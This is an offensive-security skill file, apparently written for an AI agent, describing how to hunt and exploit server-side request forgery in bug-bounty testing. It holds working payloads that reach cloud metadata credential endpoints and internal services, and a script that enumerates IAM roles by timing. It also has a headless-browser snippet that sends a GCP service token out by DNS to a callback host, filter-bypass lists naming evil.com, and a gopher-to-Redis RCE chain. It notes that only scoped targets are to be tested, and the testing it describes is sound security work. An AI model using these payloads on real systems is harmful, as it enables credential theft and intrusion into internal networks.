---
name: hunt-ssrf
description: 'Hunts server-side request forgery (SSRF) on web applications and APIs — any
  feature that fetches a URL: link previews, webhooks, image/PDF/screenshot generators,
  file-import-from-URL, and redirect followers. Covers cloud metadata credential theft
  (AWS IMDSv1 169.254.169.254, GCP metadata.google.internal, Azure IMDS), internal
  service and port reach (Kubernetes API, etcd, Redis, Elasticsearch, Consul), blind SSRF
  with mandatory out-of-band confirmation, filter and blocklist bypasses (IPv6, decimal/
  octal/hex IP, DNS rebinding, redirect chains, gopher://), and SSRF-to-RCE chains. Use
  when testing a URL-fetching parameter, hunting SSRF, reaching cloud metadata, or
  validating a blind SSRF candidate. Activates for url=/uri=/redirect=/webhook parameters,
  link-preview and image-proxy endpoints, IMDS, Burp Collaborator, and interactsh.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- SSRF
- web-application
- cloud-metadata
- IMDS
- DNS-rebinding
- gopher
- out-of-band
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1552.005
- OWASP-A10
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1552.005
- T1135
owasp:
- A10:2021-SSRF
related_skills:
- hunt-cloud-misconfig
- hunt-rce
- hunt-open-redirect
---
# Hunt: Server-Side Request Forgery (SSRF)

## When to Use

Use this skill when the target exposes any feature that fetches a URL, imports data from a
remote source, generates previews/screenshots/PDFs, processes webhooks, or follows
redirects. SSRF makes the **server itself** issue network requests — reaching internal
services, cloud metadata endpoints, and infrastructure that is otherwise unreachable from
the outside.

Every link-preview, file-import-from-URL, image proxy, webhook registration, PDF/screenshot
generator, and redirect-following endpoint is a candidate. Value is highest when the target
runs on cloud infrastructure (metadata services expose credentials) or sits inside a complex
internal network (Kubernetes, microservice meshes, internal APIs). Priority targets:

- Cloud-hosted SaaS on AWS/GCP/Azure (metadata → instance credentials)
- Kubernetes / orchestration platforms (aggregated API servers, kubelet, etcd)
- Internal developer tooling reachable via SSRF egress (CI/CD, admin panels)
- Link-preview / URL-unfurling / media-processing features
- Headless-browser features (Puppeteer/PhantomJS for screenshots or PDF) — extremely high
  value, since attacker JavaScript runs in a network-privileged context

**Authorization:** only test targets covered by an explicit, written engagement scope. SSRF
testing causes the server to make outbound connections to addresses you choose — confirm
the target and the cloud account are in scope before sending payloads.

## Prerequisites

- An out-of-band (OOB) listener you control: **Burp Collaborator**, `interactsh-client`, or
  a canarytoken (`https://canarytokens.org`). Mandatory for blind cases.
- `ffuf` + SecLists for URL-parameter discovery.
- A small HTTP redirect server (Python one-liner below) for allowlist-bypass testing.
- Knowledge of the target's cloud provider (drives which metadata endpoint to try).

## The OOB Gate (read first — non-negotiable)

**Any blind-SSRF claim requires an out-of-band confirmation. No exceptions.** This is the
grounding discipline: assert SSRF only when a receiver you control proves the server made an
outbound connection.

**NOT confirmation** (these fool people constantly):
- The server **echoing your URL back in an error** (e.g. `"The web app at http://x could not
  be found"`) — that is string formatting, not a network fetch.
- A different status code for an external URL vs `localhost` — can come from a scheme
  validator, not a fetch.
- A delayed response — can be DNS resolution inside the parser, not a completed HTTP request.

**IS confirmation:**
- A DNS lookup for your unique Collaborator subdomain in the OOB listener.
- An HTTP request to your Collaborator endpoint carrying the server's source IP / User-Agent.
- For headless/PDF contexts, a fetch from the server to your callback URL.

**Workflow:** sub-tag the callback per sink (`import.<collab>`, `preview.<collab>`) so a hit
tells you which parameter fired → send the request → wait 30–120s → poll the listener →
claim SSRF **only** after a confirmed callback. Zero callbacks ⇒ retract the claim even if
errors echo your URL.

## Workflow

### Step 1 — Map every URL-input parameter
Spider JS bundles for `fetch(userInput)`, `axios.get(params.url)`, `XMLHttpRequest` with a
variable URL; enumerate API docs; find file-import, link-preview, webhook, image-proxy, and
redirect features. High-signal parameter and path patterns:

```
?url=  ?uri=  ?endpoint=  ?redirect=  ?src=  ?source=  ?feed=  ?host=  ?target=
?dest=  ?file=  ?path=  ?callback=  ?image=  ?load=  ?fetch=
/api/*/preview  /api/*/fetch  /api/*/import  /api/*/webhook  /api/*/proxy
/api/*/render   /api/*/screenshot  /api/*/export  /api/*/link
```

### Step 2 — Prove execution with a blind callback first
Before touching internal targets, confirm the server fetches at all:

```bash
interactsh-client -v
# then, in the target parameter:
curl -s "https://target.com/api/preview?url=https://YOUR_ID.oast.pro/probe"
curl -s "https://target.com/api/fetch" -H "Content-Type: application/json" \
  -d '{"url":"https://YOUR_ID.oast.pro/probe"}'
```
A callback proves SSRF execution. No callback ⇒ stop and reassess the sink.

### Step 3 — Reach cloud metadata (the crown jewel)
```bash
# AWS IMDSv1 (no auth)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data
# GCP (needs Metadata-Flavor: Google — test if the server adds it)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Azure (needs Metadata: true header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

### Step 4 — Reach localhost and internal services
```bash
http://127.0.0.1:6443/api/v1/namespaces   # Kubernetes API
http://127.0.0.1:10250/pods               # kubelet
http://127.0.0.1:2379/v2/keys             # etcd
http://127.0.0.1:6379/                    # Redis (try gopher:// for commands)
http://127.0.0.1:9200/_cat/indices        # Elasticsearch
http://127.0.0.1:8500/v1/catalog/services # Consul
```

### Step 5 — Redirect-based SSRF (when the initial URL is validated)
If the endpoint validates the first URL but follows 30x redirects, host a redirect to an
internal address:
```python
from http.server import HTTPServer, BaseHTTPRequestHandler
class R(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(301)
        self.send_header('Location', 'http://169.254.169.254/latest/meta-data/')
        self.end_headers()
HTTPServer(('0.0.0.0', 8080), R).serve_forever()
```

### Step 6 — Blind extraction via a timing oracle
When SSRF is confirmed but content is not returned, response timing leaks size. Enumerate
AWS IAM roles by comparing fetch durations (role exists = larger JSON = slower):
```python
import subprocess, time
def t(url):
    s = time.perf_counter()
    subprocess.run(["curl","-sk",url], capture_output=True, timeout=15)
    return time.perf_counter() - s
base = t("http://169.254.169.254/latest/meta-data/")
for role in ["admin","ec2","s3","lambda","ecs","EC2Role"]:
    d = t(f"http://169.254.169.254/latest/meta-data/iam/security-credentials/{role}")
    print(f"{role}: {d:.3f}s -> {'FOUND' if d > base*1.15 else '404'}")
```
Run each test 3× and take the median — network jitter is ±50ms; skip if baseline variance
exceeds 20%.

### Step 7 — Headless / JS-execution contexts
In PDF/screenshot renderers, inject markup that fetches metadata and exfiltrates it (DNS
encoding works when the response body is not returned):
```javascript
fetch('http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
  {headers:{'Metadata-Flavor':'Google'}})
  .then(r=>r.text()).then(d=>{ new Image().src='https://'+btoa(d).slice(0,60)+'.YOUR.callback.com'; });
```

### Step 8 — Chain
With SSRF to internal services, pursue: unauthenticated admin endpoints, Redis/memcached
protocol smuggling (gopher), internal OAuth/token endpoints, and SSRF→RCE (e.g. gopher→Redis
`CONFIG SET dir` → cron/SSH key write). Document each hop with evidence before reporting.

## Bypass Reference

When `localhost` / `127.0.0.1` / `169.254.x.x` are blocked:
```
# IPv6                http://[::1]/   http://[::ffff:169.254.169.254]/
# Encoded IP          http://2130706433/  http://0x7f000001/  http://0177.0.0.1/  http://127.1/
# Resolver tricks     http://localtest.me/   http://127.0.0.1.nip.io/   http://customer.attacker.com (A→internal)
# Parser confusion    http://evil.com@127.0.0.1/   http://127.0.0.1#evil.com   http://evil.com\.127.0.0.1/
# Protocol confusion  file:///etc/passwd   dict://127.0.0.1:6379/   gopher://127.0.0.1:6379/_FLUSHALL   ldap://127.0.0.1/
# Redirect chain      https://allowlisted.com → 301 → http://169.254.169.254/
# DNS rebinding        validate→fetch with 0-TTL domain alternating public/internal A records (TOCTOU)
```

Parameter discovery:
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -u "https://target.com/api/endpoint?FUZZ=https://YOUR.callback.com" -fs 0 -mc all
```

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show *where* the request goes and *what comes back* — a
   metadata token, an internal API response, or a confirmed OOB callback tied to a specific
   internal address. "The server makes a request" alone is insufficient.
2. **What does the victim lose?** Cloud credentials → account compromise? Internal data/secrets?
   A pivot to RCE? If the answer is only "the server fetches my URL," severity is low —
   quantify the reachable blast radius.
3. **Reproducible in 10 minutes from scratch?** Endpoint still live, parameter still present,
   callback fires reliably (not intermittently), and a second person can follow the steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **IMDS** | Cloud Instance Metadata Service (`169.254.169.254`) — serves instance credentials; IMDSv1 needs no auth |
| **OOB confirmation** | Out-of-band proof (DNS/HTTP callback you control) that the server made an outbound request |
| **DNS rebinding** | Domain whose A record changes between the validation lookup and the fetch (TOCTOU bypass) |
| **gopher://** | Protocol that lets SSRF send arbitrary bytes to TCP services (e.g. Redis), enabling SSRF→RCE |
| **Blind SSRF** | SSRF where the response body is not returned — confirmed/exploited via OOB callbacks and timing |

## Tools & Systems

- **Burp Collaborator / interactsh** — OOB DNS+HTTP listeners; the only reliable blind-SSRF proof
- **ffuf** — parameter discovery against URL-fetching endpoints
- **curl** — manual payload delivery and timing oracle
- **canarytokens.org** — quick OOB tokens when Collaborator/interactsh aren't set up

## Common Pitfalls

- **Calling an echoed URL "SSRF."** The classic false positive — error strings that contain
  your URL are formatting, not fetching. Require an OOB callback (see the OOB Gate).
- **Allowlist-then-redirect.** Validating only the first URL while following 30x redirects is
  the most common real bug — always test redirect chains.
- **IMDSv1 assumptions.** GCP needs `Metadata-Flavor: Google`; Azure needs `Metadata: true`.
  If the server doesn't add the header, look for CRLF/header-injection to set it.
- **Flaky timing oracles.** Network jitter masks the signal — median of 3, drop high-variance
  baselines.
- **Stopping at "server fetched my URL."** Without reaching credentials, internal data, or a
  chain, severity is low — push to demonstrate real impact.

## Related Skills & Chains

- **hunt-cloud-misconfig** — internal-only buckets/APIs become reachable through SSRF egress.
- **hunt-rce** — internal Redis/Memcached are unauthenticated by default; SSRF + gopher → RCE.
- **hunt-open-redirect** — open redirects feed the redirect-chain bypass above.
- Pairs with Hannibal's dork `params_ssrf` category: dorks surface candidate `?url=`/`?redirect=`
  parameters; this skill confirms and exploits them.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
